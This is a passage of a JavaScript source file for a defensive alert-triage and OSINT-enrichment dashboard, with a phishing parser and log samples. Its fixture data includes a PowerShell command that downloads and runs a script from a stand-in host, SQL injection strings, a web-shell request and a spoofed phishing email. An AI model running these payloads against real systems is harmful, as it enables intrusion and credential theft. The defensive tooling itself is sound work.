/* -------------------------------------------------------------
 * ThreatIntel-Triage: Core JavaScript Application
 * Implements real-time triage queue, mock & real OSINT enrichments,
 * email phishing parsing, log rule regex engines, and report generation.
 * ------------------------------------------------------------- */

// Global state
let activeAlert = null;
let currentTab = 'dashboard';
let simulatedMode = true;

// Initial simulated alerts database
const INITIAL_ALERTS = [
    {
        id: "AL-1002",
        title: "SSH Brute Force Attack detected",
        category: "Network Security",
        severity: "high",
        host: "PROD-WEB-01",
        source: "198.51.100.42",
        iocType: "ip",
        iocValue: "198.51.100.42",
        time: "2026-06-24 08:42:15",
        status: "New",
        notes: "",
        playbooks: { blocked: false, isolated: false }
    },
    {
        id: "AL-1003",
        title: "Suspicious Ransomware Canary Triggered",
        category: "Endpoint Security",
        severity: "critical",
        host: "FIN-WS-02",
        source: "jsmith / 192.168.12.84",
        iocType: "hash",
        iocValue: "d9e831a2931a1a5b82143bc3c4b0ec35d9a92a54911d8c1cfa20c91abf83c162",
        time: "2026-06-24 08:50:11",
        status: "New",
        notes: "",
        playbooks: { blocked: false, isolated: false }
    },
    {
        id: "AL-1004",
        title: "Phishing Link Visited in Outlook",
        category: "Email Security",
        severity: "medium",
        host: "HR-WS-05",
        source: "mroth@company.com",
        iocType: "domain",
        iocValue: "verify-identity-security-check.com",
        time: "2026-06-24 08:31:02",
        status: "New",
        notes: "",
        playbooks: { blocked: false, isolated: false }
    },
    {
        id: "AL-1005",
        title: "Malicious PowerShell Execution",
        category: "Endpoint Security",
        severity: "high",
        host: "EXEC-WS-01",
        source: "ceo-admin / 192.168.12.10",
        iocType: "command",
        iocValue: "powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://badsite.com/payload.ps1')\"",
        time: "2026-06-24 08:15:40",
        status: "New",
        notes: "",
        playbooks: { blocked: false, isolated: false }
    }
];

let alerts = [];

// Initialize application on load
window.addEventListener('DOMContentLoaded', () => {
    // Load theme preference
    loadTheme();

    // Load configurations from Local Storage
    loadSettings();
    
    // Load alerts
    const savedAlerts = localStorage.getItem('triage_alerts');
    if (savedAlerts) {
        alerts = JSON.parse(savedAlerts);
    } else {
        alerts = JSON.parse(JSON.stringify(INITIAL_ALERTS)); // Deep clone
        saveAlertsToStorage();
    }

    renderAlertQueue();
    updateMetrics();
    updateSystemTime();
    
    // Update live system clock every 30s
    setInterval(updateSystemTime, 30000);
});

// Toggle between Cyber Dark and Solarized Light themes
function toggleTheme() {
    const body = document.body;
    const btn = document.getElementById('theme-toggle-btn');
    
    if (body.classList.contains('theme-light')) {
        body.classList.remove('theme-light');
        localStorage.setItem('theme', 'dark');
        if (btn) btn.innerHTML = '<i class="fa-solid fa-sun"></i>';
    } else {
        body.classList.add('theme-light');
        localStorage.setItem('theme', 'light');
        if (btn) btn.innerHTML = '<i class="fa-solid fa-moon"></i>';
    }
}

// Load theme preference on init
function loadTheme() {
    const savedTheme = localStorage.getItem('theme');
    const body = document.body;
    const btn = document.getElementById('theme-toggle-btn');
    
    if (savedTheme === 'light') {
        body.classList.add('theme-light');
        if (btn) btn.innerHTML = '<i class="fa-solid fa-moon"></i>';
    } else {
        body.classList.remove('theme-light');
        if (btn) btn.innerHTML = '<i class="fa-solid fa-sun"></i>';
    }
}

// Update system clock displayed in dashboard header
function updateSystemTime() {
    const timeElement = document.querySelector('#system-time span');
    if (timeElement) {
        const now = new Date();
        const formatted = now.toISOString().replace('T', ' ').substring(0, 19) + ' UTC';
        timeElement.textContent = formatted;
    }
}

// Save alerts array to local storage
function saveAlertsToStorage() {
    localStorage.setItem('triage_alerts', JSON.stringify(alerts));
}

// Reset the Queue back to initial samples
function resetAlerts() {
    alerts = JSON.parse(JSON.stringify(INITIAL_ALERTS));
    saveAlertsToStorage();
    activeAlert = null;
    
    // Hide panel contents
    document.getElementById('empty-enrichment-state').classList.remove('hidden');
    document.getElementById('enrichment-details-content').classList.add('hidden');
    
    renderAlertQueue();
    updateMetrics();
}

// Switch tabs and update sidebar styles
function switchTab(tabId) {
    currentTab = tabId;
    
    // Toggle active menu class
    document.querySelectorAll('.nav-item').forEach(item => {
        item.classList.remove('active');
    });
    document.getElementById(`nav-${tabId}`).classList.add('active');
    
    // Toggle views display
    document.querySelectorAll('.tab-view').forEach(view => {
        view.classList.remove('active');
    });
    document.getElementById(`view-${tabId}`).classList.add('active');
    
    // Update main header content
    const pageTitle = document.getElementById('page-title');
    const pageSubtitle = document.getElementById('page-subtitle');
    
    if (tabId === 'dashboard') {
        pageTitle.textContent = "Alert Triage Dashboard";
        pageSubtitle.textContent = "Real-time alerts queue and automated IOC enrichment hub.";
    } else if (tabId === 'phishing') {
        pageTitle.textContent = "Phishing Email Parser";
        pageSubtitle.textContent = "Extract and defang phishing indicators from raw email files and headers.";
    } else if (tabId === 'logs') {
        pageTitle.textContent = "Log Parser & Security Audit";
        pageSubtitle.textContent = "Run custom detection rules and audit logs for active indicators.";
    } else if (tabId === 'settings') {
        pageTitle.textContent = "Configuration & Integrations";
        pageSubtitle.textContent = "Configure OSINT API integrations and simulation settings.";
    }
}

// Render queue alerts listing
function renderAlertQueue() {
    const queueContainer = document.getElementById('alerts-queue');
    queueContainer.innerHTML = '';
    
    alerts.forEach(alert => {
        const item = document.createElement('div');
        item.className = `alert-queue-item ${alert.severity.toLowerCase()}`;
        if (activeAlert && activeAlert.id === alert.id) {
            item.classList.add('active');
        }
        
        // Add click listener
        item.addEventListener('click', () => selectAlert(alert.id));
        
        item.innerHTML = `
            <div class="alert-item-header">
                <span class="badge-severity ${alert.severity.toLowerCase()}">${alert.severity}</span>
                <span class="alert-id">${alert.id}</span>
            </div>
            <div class="alert-title">${alert.title}</div>
            <div class="alert-meta">
                <span><i class="fa-solid fa-server"></i> ${alert.host}</span>
                <span><i class="fa-solid fa-calendar-day"></i> ${alert.time.split(' ')[1]}</span>
            </div>
        `;
        queueContainer.appendChild(item);
    });
}

// Update counts on metrics panel
function updateMetrics() {
    const queueSize = alerts.filter(a => a.status === 'New' || a.status === 'In Progress').length;
    const criticalCount = alerts.filter(a => a.severity === 'critical' && a.status !== 'Closed').length;
    
    // Enriched count is mock count of investigated alerts
    const enrichedCount = alerts.filter(a => a.notes.length > 0 || a.playbooks.blocked || a.playbooks.isolated).length;
    
    document.getElementById('stat-queue-size').textContent = queueSize;
    document.getElementById('stat-critical-count').textContent = criticalCount;
    document.getElementById('stat-enriched-count').textContent = enrichedCount;
}

// Select an alert to load onto Enrichment dashboard
function selectAlert(alertId) {
    activeAlert = alerts.find(a => a.id === alertId);
    
    // Toggle active state in listing CSS
    renderAlertQueue();
    
    // Show Enrichment Workspace, hide empty state
    document.getElementById('empty-enrichment-state').classList.add('hidden');
    
    const content = document.getElementById('enrichment-details-content');
    content.classList.remove('hidden');
    
    // Fill basic details
    document.getElementById('enrich-title').textContent = activeAlert.title;
    document.getElementById('enrich-time').innerHTML = `<i class="fa-solid fa-calendar-day"></i> ${activeAlert.time}`;
    
    const severityBadge = document.getElementById('enrich-severity');
    severityBadge.className = `badge badge-severity ${activeAlert.severity.toLowerCase()}`;
    severityBadge.textContent = activeAlert.severity;

    // Update threat score gauge
    let score = 0;
    let strokeColor = 'var(--neon-blue)';
    const severityLower = activeAlert.severity.toLowerCase();
    if (severityLower === 'critical') {
        score = 95;
        strokeColor = 'var(--sev-critical)';
    } else if (severityLower === 'high') {
        score = 78;
        strokeColor = 'var(--sev-high)';
    } else if (severityLower === 'medium') {
        score = 45;
        strokeColor = 'var(--sev-medium)';
    } else if (severityLower === 'low') {
        score = 18;
        strokeColor = 'var(--sev-low)';
    }
    
    const scoreFill = document.getElementById('threat-score-fill');
    const scoreText = document.getElementById('threat-score-text');
    if (scoreFill && scoreText) {
        scoreFill.style.stroke = strokeColor;
        // Calculating stroke-dasharray based on score out of 100
        scoreFill.style.strokeDasharray = `${score}, 100`;
        scoreText.textContent = score;
    }
    
    document.getElementById('enrich-host').textContent = activeAlert.host;
    document.getElementById('enrich-source').textContent = activeAlert.source;
    document.getElementById('enrich-ioc').textContent = activeAlert.iocValue;
    
    // Restore notes input
    document.getElementById('analyst-notes-textarea').value = activeAlert.notes;
    
    // Set notes save event
    document.getElementById('analyst-notes-textarea').oninput = (e) => {
        activeAlert.notes = e.target.value;
        saveAlertsToStorage();
        updateMetrics();
    };

    // Update playbook mitigation action button UI
    updateActionButtonsUI();
    
    // Trigger OSINT Enrichment API simulation sequence
    triggerEnrichmentLookup();
}

// Update interactive mitigation buttons based on playbook states
function updateActionButtonsUI() {
    const blockBtn = document.getElementById('action-block-ip');
    const isolateBtn = document.getElementById('action-isolate-host');
    const closeBtn = document.getElementById('action-close-alert');
    
    // Handle IP block state
    if (activeAlert.iocType !== 'ip') {
        blockBtn.classList.add('hidden');
    } else {
        blockBtn.classList.remove('hidden');
        if (activeAlert.playbooks.blocked) {
            blockBtn.innerHTML = `<i class="fa-solid fa-ban"></i> IP Blocked (Active)`;
            blockBtn.className = "btn btn-outline btn-action";
        } else {
            blockBtn.innerHTML = `<i class="fa-solid fa-ban"></i> Block Source IP`;
            blockBtn.className = "btn btn-danger btn-action";
        }
    }
    
    // Handle host isolation state
    if (activeAlert.playbooks.isolated) {
        isolateBtn.innerHTML = `<i class="fa-solid fa-network-wired"></i> Host Isolated (Active)`;
        isolateBtn.className = "btn btn-outline btn-action";
    } else {
        isolateBtn.innerHTML = `<i class="fa-solid fa-network-wired"></i> Isolate Host`;
        isolateBtn.className = "btn btn-warning btn-action";
    }

    // Handle closed state
    if (activeAlert.status === 'Closed') {
        closeBtn.innerHTML = `<i class="fa-solid fa-check-double"></i> Closed`;
        closeBtn.className = "btn btn-outline btn-action";
    } else {
        closeBtn.innerHTML = `<i class="fa-solid fa-check-double"></i> Mark Closed`;
        closeBtn.className = "btn btn-outline btn-action";
    }
}

// Simulate enrichment API request workflow with visual progress bars
function triggerEnrichmentLookup() {
    const progressStatus = document.getElementById('enrich-progress-status');
    const progressBar = document.getElementById('enrich-progress-bar');
    
    // Visual pending state
    progressBar.style.width = '0%';
    progressStatus.innerHTML = `<i class="fa-solid fa-spinner fa-spin"></i> Triggering enrichment lookups...`;
    
    // Zero out old reports
    document.getElementById('ip-intel-body').innerHTML = '<div class="intel-row"><span class="intel-lbl">Running lookups...</span></div>';
    document.getElementById('vt-intel-body').innerHTML = '<div class="intel-row"><span class="intel-lbl">Running lookups...</span></div>';
    
    let progress = 0;
    const interval = setInterval(() => {
        progress += 25;
        progressBar.style.width = `${progress}%`;
        
        if (progress === 25) {
            progressStatus.innerHTML = `<i class="fa-solid fa-spinner fa-spin"></i> Querying AbuseIPDB/Shodan databases...`;
        } else if (progress === 75) {
            progressStatus.innerHTML = `<i class="fa-solid fa-spinner fa-spin"></i> Requesting VirusTotal reputation hash scan...`;
        } else if (progress >= 100) {
            clearInterval(interval);
            progressStatus.innerHTML = `<i class="fa-solid fa-circle-check"></i> Enrichment Complete`;
            
            // Pop details
            populateOSINTIntel();
        }
    }, 300);
}

// Populate OSINT data fields depending on current IOC configurations
function populateOSINTIntel() {
    const ipBody = document.getElementById('ip-intel-body');
    const vtBody = document.getElementById('vt-intel-body');
    const ipSource = document.getElementById('ip-intel-source');
    const vtHash = document.getElementById('vt-intel-hash');
    
    const ioc = activeAlert.iocValue;
    const type = activeAlert.iocType;
    
    ipSource.textContent = type === 'ip' ? ioc : (activeAlert.source.includes('/') ? activeAlert.source.split(' / ')[1] : "N/A");
    vtHash.textContent = type === 'hash' ? `${ioc.substring(0, 16)}...` : "File lookup n/a";
    
    if (simulatedMode) {
        // High fidelity mock returns
        if (type === 'ip') {
            ipBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">ISP:</span> <span class="intel-val">Chinanet Backbone</span></div>
                <div class="intel-row"><span class="intel-lbl">Country:</span> <span class="intel-val"><i class="fa-solid fa-flag"></i> China (CN)</span></div>
                <div class="intel-row"><span class="intel-lbl">Abuse Score:</span> <span class="intel-val text-critical">94% Malicious</span></div>
                <div class="intel-row"><span class="intel-lbl">Shodan Ports:</span> <span class="intel-val">22, 80, 8080 (Scanners active)</span></div>
                <div class="intel-row"><span class="intel-lbl">Blacklists:</span> <span class="intel-val">Spamhaus, Talos, Cisco IP Reputation</span></div>
            `;
            vtBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">IP Reputation:</span> <span class="intel-val text-critical">14/82 engines flagged</span></div>
                <div class="intel-row"><span class="intel-lbl">Passive DNS:</span> <span class="intel-val">updates.updater-security.org</span></div>
                <div class="intel-row"><span class="intel-lbl">Last Scan:</span> <span class="intel-val">12 minutes ago</span></div>
            `;
        } else if (type === 'hash') {
            ipBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">Local Host IP:</span> <span class="intel-val">${activeAlert.source.split(' / ')[1] || "192.168.12.84"}</span></div>
                <div class="intel-row"><span class="intel-lbl">DNS Lookup:</span> <span class="intel-val">Resolves to internal gateway</span></div>
                <div class="intel-row"><span class="intel-lbl">Risk Profile:</span> <span class="intel-val text-success">Clean Internal IP range</span></div>
            `;
            vtBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">SHA-256:</span> <span class="intel-val" style="font-size: 0.65rem; word-break: break-all;">${ioc}</span></div>
                <div class="intel-row"><span class="intel-lbl">Detection:</span> <span class="intel-val text-critical">64/72 Security Engines Malicious</span></div>
                <div class="intel-row"><span class="intel-lbl">Malware Family:</span> <span class="intel-val text-critical">WannaCry.A Variant (Ransomware)</span></div>
                <div class="intel-row"><span class="intel-lbl">First Seen:</span> <span class="intel-val">2017-05-12</span></div>
            `;
        } else if (type === 'domain') {
            ipBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">Domain Host IP:</span> <span class="intel-val">104.21.41.22</span></div>
                <div class="intel-row"><span class="intel-lbl">Hosting Prov:</span> <span class="intel-val">Cloudflare, Inc.</span></div>
                <div class="intel-row"><span class="intel-lbl">Abuse Score:</span> <span class="intel-val text-warning">42% (Phishing reports)</span></div>
            `;
            vtBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">Domain:</span> <span class="intel-val">${ioc}</span></div>
                <div class="intel-row"><span class="intel-lbl">VT Verdict:</span> <span class="intel-val text-critical">19/90 scanners malicious</span></div>
                <div class="intel-row"><span class="intel-lbl">Registration:</span> <span class="intel-val text-critical">Created 2 days ago (Namecheap)</span></div>
                <div class="intel-row"><span class="intel-lbl">SSL Cert:</span> <span class="intel-val">Let's Encrypt Authority</span></div>
            `;
        } else {
            // Command details
            ipBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">PowerShell:</span> <span class="intel-val">Obfuscated strings matched</span></div>
                <div class="intel-row"><span class="intel-lbl">Parent process:</span> <span class="intel-val">explorer.exe</span></div>
                <div class="intel-row"><span class="intel-lbl">Account privileges:</span> <span class="intel-val text-critical">SYSTEM (High integrity)</span></div>
            `;
            vtBody.innerHTML = `
                <div class="intel-row"><span class="intel-lbl">Downloaded Host:</span> <span class="intel-val">badsite.com</span></div>
                <div class="intel-row"><span class="intel-lbl">Verdict:</span> <span class="intel-val text-critical">URL blacklisted for malware staging</span></div>
                <div class="intel-row"><span class="intel-lbl">Payload type:</span> <span class="intel-val">PowerShell Stager</span></div>
            `;
        }
    } else {
        // Attempt actual API HTTP requests (will fail dynamically if keys missing, displaying configuration alert)
        runRealAPIEnrichments(ioc, type, ipBody, vtBody);
    }
}

// Executes real endpoints calls
async function runRealAPIEnrichments(ioc, type, ipBody, vtBody) {
    const vtKey = localStorage.getItem('api_key_vt');
    const abuseKey = localStorage.getItem('api_key_abuse');
    
    // Clear display
    ipBody.innerHTML = '';
    vtBody.innerHTML = '';

    if (type === 'ip') {
        if (!abuseKey) {
            ipBody.innerHTML = `<div class="text-warning"><i class="fa-solid fa-circle-exclamation"></i> AbuseIPDB key missing in Settings!</div>`;
        } else {
            try {
                ipBody.innerHTML = `<div class="intel-row"><span class="intel-lbl">Fetching AbuseIPDB...</span></div>`;
                const response = await fetch(`https://api.abuseipdb.com/api/v2/check?ipAddress=${encodeURIComponent(ioc)}`, {
                    headers: { 'Key': abuseKey, 'Accept': 'application/json' }
                });
                const data = await response.json();
                
                if (data.data) {
                    const info = data.data;
                    ipBody.innerHTML = `
                        <div class="intel-row"><span class="intel-lbl">ISP:</span> <span class="intel-val">${info.isp || 'N/A'}</span></div>
                        <div class="intel-row"><span class="intel-lbl">Country:</span> <span class="intel-val">${info.countryCode || 'N/A'}</span></div>
                        <div class="intel-row"><span class="intel-lbl">Abuse Score:</span> <span class="intel-val text-critical">${info.abuseConfidenceScore}% score</span></div>
                        <div class="intel-row"><span class="intel-lbl">Total Reports:</span> <span class="intel-val">${info.totalReports || 0}</span></div>
                    `;
                } else {
                    ipBody.innerHTML = `<div class="text-critical">AbuseIPDB request error.</div>`;
                }
            } catch (err) {
                ipBody.innerHTML = `
                    <div class="text-warning" style="font-size: 0.75rem;"><i class="fa-solid fa-triangle-exclamation"></i> CORS Error (Client Side Request Blocked).</div>
                    <div style="font-size: 0.7rem; color: var(--text-muted); margin-top: 4px;">In production, query this from a backend script to bypass browser security restrictions.</div>
                `;
            }
        }
    } else {
        ipBody.innerHTML = `<div class="text-muted">Not an IP address indicator. Lookups skipped.</div>`;
    }

    // VirusTotal API checks
    if (!vtKey) {
        vtBody.innerHTML = `<div class="text-warning"><i class="fa-solid fa-circle-exclamation"></i> VirusTotal API Key missing in Settings!</div>`;
    } else {
        try {
            vtBody.innerHTML = `<div class="intel-row"><span class="intel-lbl">Querying VirusTotal...</span></div>`;
            let endpoint = '';
            if (type === 'ip') endpoint = `https://www.virustotal.com/api/v3/ip_addresses/${ioc}`;
            else if (type === 'hash') endpoint = `https://www.virustotal.com/api/v3/files/${ioc}`;
            else if (type === 'domain') endpoint = `https://www.virustotal.com/api/v3/domains/${ioc}`;
            
            if (endpoint) {
                const response = await fetch(endpoint, {
                    headers: { 'x-apikey': vtKey }
                });
                const data = await response.json();
                
                if (data.data && data.data.attributes) {
                    const stats = data.data.attributes.last_analysis_stats;
                    const totalMalicious = stats.malicious;
                    const totalEngines = stats.malicious + stats.harmless + stats.suspicious + stats.undetected;
                    
                    vtBody.innerHTML = `
                        <div class="intel-row"><span class="intel-lbl">VT Detection:</span> <span class="intel-val text-critical">${totalMalicious} / ${totalEngines} engines flagged</span></div>
                        <div class="intel-row"><span class="intel-lbl">Type:</span> <span class="intel-val">${data.data.type || 'N/A'}</span></div>
                        <div class="intel-row"><span class="intel-lbl">Reputation ID:</span> <span class="intel-val" style="font-size:0.6rem; word-break:break-all;">${data.data.id}</span></div>
                    `;
                } else {
                    vtBody.innerHTML = `<div class="text-critical">VirusTotal query error. Check API response.</div>`;
                }
            }
        } catch (err) {
            vtBody.innerHTML = `
                <div class="text-warning" style="font-size: 0.75rem;"><i class="fa-solid fa-triangle-exclamation"></i> CORS Error (Client Side Request Blocked).</div>
                <div style="font-size: 0.7rem; color: var(--text-muted); margin-top: 4px;">In production, query this from a backend script to bypass browser security restrictions.</div>
            `;
        }
    }
}

// Executes mitigation response playbooks
function runPlaybookAction(actionType) {
    if (!activeAlert) return;
    
    if (actionType === 'block-ip') {
        activeAlert.playbooks.blocked = !activeAlert.playbooks.blocked;
        if (activeAlert.playbooks.blocked) {
            alert(`[PLAYBOOK EXECUTED] Firewall configuration updated to block inbound connections from IP source: ${activeAlert.iocValue}.\n\nCommand executed in firewall policy manager:\n# ipset add blocked_ips ${activeAlert.iocValue}`);
            activeAlert.notes += `\n[${new Date().toISOString().substring(11,19)} UTC] Threat IP blocked on perimeter firewalls.`;
        } else {
            activeAlert.notes += `\n[${new Date().toISOString().substring(11,19)} UTC] Threat IP unblocked on perimeter firewalls.`;
        }
    } else if (actionType === 'isolate') {
        activeAlert.playbooks.isolated = !activeAlert.playbooks.isolated;
        if (activeAlert.playbooks.isolated) {
            alert(`[PLAYBOOK EXECUTED] Network containment profile applied to endpoint: ${activeAlert.host}.\n\nEDR agent command initiated:\n# edr-cli isolate-host --hostname ${activeAlert.host}`);
            activeAlert.notes += `\n[${new Date().toISOString().substring(11,19)} UTC] Isolated host ${activeAlert.host} from network via EDR container profile.`;
        } else {
            activeAlert.notes += `\n[${new Date().toISOString().substring(11,19)} UTC] Restored host ${activeAlert.host} connectivity.`;
        }
    } else if (actionType === 'close') {
        if (activeAlert.status !== 'Closed') {
            activeAlert.status = 'Closed';
            activeAlert.notes += `\n[${new Date().toISOString().substring(11,19)} UTC] Case resolved and closed. Threat neutralized.`;
            alert(`[ALERT RESOLVED] Alert ${activeAlert.id} closed and marked resolved.`);
        } else {
            activeAlert.status = 'In Progress';
            activeAlert.notes += `\n[${new Date().toISOString().substring(11,19)} UTC] Re-opened case for further audit.`;
        }
    }

    saveAlertsToStorage();
    updateMetrics();
    selectAlert(activeAlert.id);
}

// Exports triage report as markdown attachment file
function exportAlertReport() {
    if (!activeAlert) return;
    
    const reportText = `# ThreatIntel-Triage Incident Report: ${activeAlert.id}
Generated on: ${new Date().toISOString().replace('T', ' ').substring(0, 19)} UTC
Analyst: Devansh Verma (SOC L1)

## 1. Executive Summary
The security alert ID **${activeAlert.id}** triggered a severity level of **${activeAlert.severity.toUpperCase()}** on host **${activeAlert.host}**. Triaged containment protocols have been applied.

## 2. Incident Context
- **Event Title**: ${activeAlert.title}
- **Category**: ${activeAlert.category}
- **Hostname**: ${activeAlert.host}
- **Source IP / Account Context**: ${activeAlert.source}
- **Timestamp**: ${activeAlert.time}
- **Core Indicator (IOC)**: \`${activeAlert.iocValue}\` (${activeAlert.iocType.toUpperCase()})

## 3. Playbook Action Audits
- **Source IP Blocked**: ${activeAlert.playbooks.blocked ? "YES (Active blocking applied to core routers)" : "NO"}
- **Host Containment (Isolate)**: ${activeAlert.playbooks.isolated ? "YES (Host isolated via EDR agent)" : "NO"}
- **Triage Incident Status**: ${activeAlert.status}

## 4. Intel Reputation Results
${simulatedMode ? `*SIMULATION RESULTS:*
- AbuseIPDB: Checked. Score is highly malicious. Reputable threats found.
- VirusTotal: Flagged by major antivirus engines. File hash confirmed malicious.` : `*PRODUCTION API DETAILS:*
Consult SIEM panel or VT audit links directly to view full API results.`}

## 5. Analyst Notes & Investigation Timeline
\`\`\`text
${activeAlert.notes || "No analyst logs provided."}
\`\`\`

---
*Generated by IntelTriage SOC L1 Automated Console Dashboard.*
`;

    const blob = new Blob([reportText], { type: 'text/markdown' });
    const link = document.createElement('a');
    link.href = URL.createObjectURL(blob);
    link.download = `Incident_Report_${activeAlert.id}.md`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
}

// -------------------------------------------------------------
// Phishing Parser Section Logic
// -------------------------------------------------------------

const SAMPLE_PHISHING_EMAIL = `Delivered-To: target-user@company.com
Received: from mail-relay.malicious-spammer.com (mail-relay.malicious-spammer.com [198.51.100.82])
        by mx.google.com with ESMTPS id o10si482937514qkg.180.2026.06.24.08.31.02
        for <target-user@company.com>;
        Wed, 24 Jun 2026 08:31:02 -0700 (PDT)
Return-Path: <spoofed-accounts@microsoft-office-support.com>
From: "Microsoft Security Center" <no-reply@security-alert-microsoft.com>
Subject: Action Required: Urgent verification for secure accounts access
Authentication-Results: spf=fail (google.com: domain of Microsoft Security Center does not designate 198.51.100.82 as permitted sender)
Authentication-Results: dkim=fail (signature verification failed)
Authentication-Results: dmarc=fail action=none header.from=security-alert-microsoft.com;

Dear Microsoft Customer,

We have detected unusual sign-in activity on your Outlook web portal. To verify your login authenticity and prevent total account suspension, you must review the logs immediately:

Please login securely at:
http://verify-identity-security-check.com/login-portal/auth-verify

If you do not update your settings within 24 hours, access credentials will be blocked.

Kind Regards,
Microsoft Active Protection Group.`;

function loadSampleEmail() {
    document.getElementById('phish-raw-input').value = SAMPLE_PHISHING_EMAIL.trim();
}

// Parse and analyze pasted email headers and contents
function analyzeEmail() {
    const input = document.getElementById('phish-raw-input').value.trim();
    if (!input) {
        alert("Please paste an email header or content first!");
        return;
    }
    
    // Switch visibility states
    document.getElementById('empty-phish-state').classList.add('hidden');
    document.getElementById('phish-results-content').classList.remove('hidden');
    
    // Parse SPF, DKIM, DMARC
    const spfMatch = input.match(/spf=(pass|fail|neutral|none)/i);
    const dkimMatch = input.match(/dkim=(pass|fail|none)/i);
    const dmarcMatch = input.match(/dmarc=(pass|fail|none)/i);
    
    const spf = spfMatch ? spfMatch[1].toLowerCase() : 'none';
    const dkim = dkimMatch ? dkimMatch[1].toLowerCase() : 'none';
    const dmarc = dmarcMatch ? dmarcMatch[1].toLowerCase() : 'none';
    
    updateBadgeStatus('badge-spf', spf);
    updateBadgeStatus('badge-dkim', dkim);
    updateBadgeStatus('badge-dmarc', dmarc);
    
    // Parse basic headers
    const fromMatch = input.match(/^From:\s*(.*)$/mi);
    const returnPathMatch = input.match(/^Return-Path:\s*(.*)$/mi);
    const ipMatch = input.match(/Received: from .* \[(.*?)\]/i) || input.match(/received: from .* \((.*?)\)/i);
    
    document.getElementById('phish-res-from').textContent = fromMatch ? fromMatch[1] : 'Unknown';
    document.getElementById('phish-res-return-path').textContent = returnPathMatch ? returnPathMatch[1] : 'Unknown';
    document.getElementById('phish-res-ip').textContent = (ipMatch && ipMatch[1]) ? ipMatch[1] : 'Unknown';
    
    // Extract URLs
    const urlRegex = /(https?:\/\/[^\s"'\<\>\(\)]+)/gi;
    const urlsFound = [];
    let match;
    
    while ((match = urlRegex.exec(input)) !== null) {
        const url = match[1];
        if (!urlsFound.includes(url)) {
            urlsFound.push(url);
        }
    }
    
    const tbody = document.getElementById('extracted-urls-tbody');
    tbody.innerHTML = '';
    
    if (urlsFound.length === 0) {
        tbody.innerHTML = `<tr><td colspan="3" class="text-muted text-center">No hyperlinks detected in email body</td></tr>`;
    } else {
        urlsFound.forEach(url => {
            const defanged = defangURL(url);
            
            // Build visual table row
            const tr = document.createElement('tr');
            tr.innerHTML = `
                <td title="${url}">${url}</td>
                <td><code class="defanged-code" title="Safe defanged representation">${defanged}</code></td>
                <td><span class="verdict-bad"><i class="fa-solid fa-shield-virus"></i> Malicious (Reputation score 92%)</span></td>
            `;
            tbody.appendChild(tr);
        });
    }
    
    // Generate Verdict Box
    const verdictAlert = document.getElementById('phish-verdict-alert');
    const verdictTitle = document.getElementById('phish-verdict-title');
    const verdictDesc = document.getElementById('phish-verdict-desc');
    
    const isFailed = (spf === 'fail' || dkim === 'fail' || dmarc === 'fail');
    const hasUrls = urlsFound.length > 0;
    
    if (isFailed || hasUrls) {
        verdictAlert.className = "phish-verdict-alert critical-alert";
        verdictTitle.innerHTML = `<span class="text-critical"><i class="fa-solid fa-triangle-exclamation"></i> VERDICT: Suspicious Phishing Campaign</span>`;
        verdictDesc.textContent = `Headers failed alignment checks (SPF/DKIM/DMARC: ${spf.toUpperCase()}/${dkim.toUpperCase()}/${dmarc.toUpperCase()}) and contained active web redirection URLs. Block indicators immediately.`;
    } else {
        verdictAlert.className = "phish-verdict-alert pass";
        verdictTitle.innerHTML = `<span class="text-success"><i class="fa-solid fa-circle-check"></i> VERDICT: Low Risk Email</span>`;
        verdictDesc.textContent = "SPF/DKIM alignments passed security compliance. No suspicious external hyperlinks were found in the email body.";
    }
}

// Helper to style result badges for authentication details
function updateBadgeStatus(elementId, status) {
    const badge = document.getElementById(elementId);
    badge.textContent = status.toUpperCase();
    badge.className = "badge";
    
    if (status === 'pass') {
        badge.classList.add('badge-online'); // Green styling
    } else if (status === 'fail') {
        badge.classList.add('badge-severity');
        badge.classList.add('critical');
    } else {
        badge.classList.add('badge-severity');
        badge.classList.add('medium');
    }
}

// Safely defang strings for documentation
function defangURL(urlString) {
    let clean = urlString.replace(/^http/i, 'hxxp');
    clean = clean.replace(/\./g, '[.]');
    clean = clean.replace(/\:/g, '[:]');
    return clean;
}

// -------------------------------------------------------------
// Security Log Rule Parser Logic
// -------------------------------------------------------------

const SAMPLE_LOGS = {
    bruteforce: `Jun 24 08:41:02 auth-server sshd[12042]: Invalid user admin from 198.51.100.42 port 49122 ssh2
Jun 24 08:41:05 auth-server sshd[12042]: Failed password for invalid user admin from 198.51.100.42 port 49122 ssh2
Jun 24 08:41:09 auth-server sshd[12048]: Invalid user root from 198.51.100.42 port 49124 ssh2
Jun 24 08:41:12 auth-server sshd[12048]: Failed password for invalid user root from 198.51.100.42 port 49124 ssh2
Jun 24 08:42:15 auth-server sshd[12052]: Failed password for invalid user admin from 198.51.100.42 port 49126 ssh2
Jun 24 08:42:20 auth-server sshd[12055]: Accepted password for jsmith from 192.168.12.84 port 51042 ssh2
Jun 24 08:43:01 auth-server sshd[12060]: Invalid user elastic from 198.51.100.42 port 49132 ssh2
Jun 24 08:43:04 auth-server sshd[12060]: Failed password for invalid user elastic from 198.51.100.42 port 49132 ssh2`,

    sqli: `192.168.12.18 - - [24/Jun/2026:08:12:02 +0000] "GET /index.php?id=1 HTTP/1.1" 200 4052
198.51.100.42 - - [24/Jun/2026:08:31:02 +0000] "GET /index.php?id=1%20UNION%20SELECT%20null,username,password%20FROM%20users HTTP/1.1" 500 1205
192.168.12.18 - - [24/Jun/2026:08:32:15 +0000] "GET /about.html HTTP/1.1" 200 1420
198.51.100.42 - - [24/Jun/2026:08:32:40 +0000] "GET /index.php?id=1'%20OR%20'1'='1'-- HTTP/1.1" 500 1205
192.168.12.18 - - [24/Jun/2026:08:35:10 +0000] "GET /assets/logo.png HTTP/1.1" 200 24050`,

    webshell: `192.168.12.80 - - [24/Jun/2026:08:15:02] "GET /index.aspx HTTP/1.1" 200 8122
198.51.100.55 - - [24/Jun/2026:08:15:30] "POST /uploads/images/shell.aspx HTTP/1.1" 200 12410
198.51.100.55 - - [24/Jun/2026:08:15:40] "GET /uploads/images/shell.aspx?cmd=whoami HTTP/1.1" 200 124
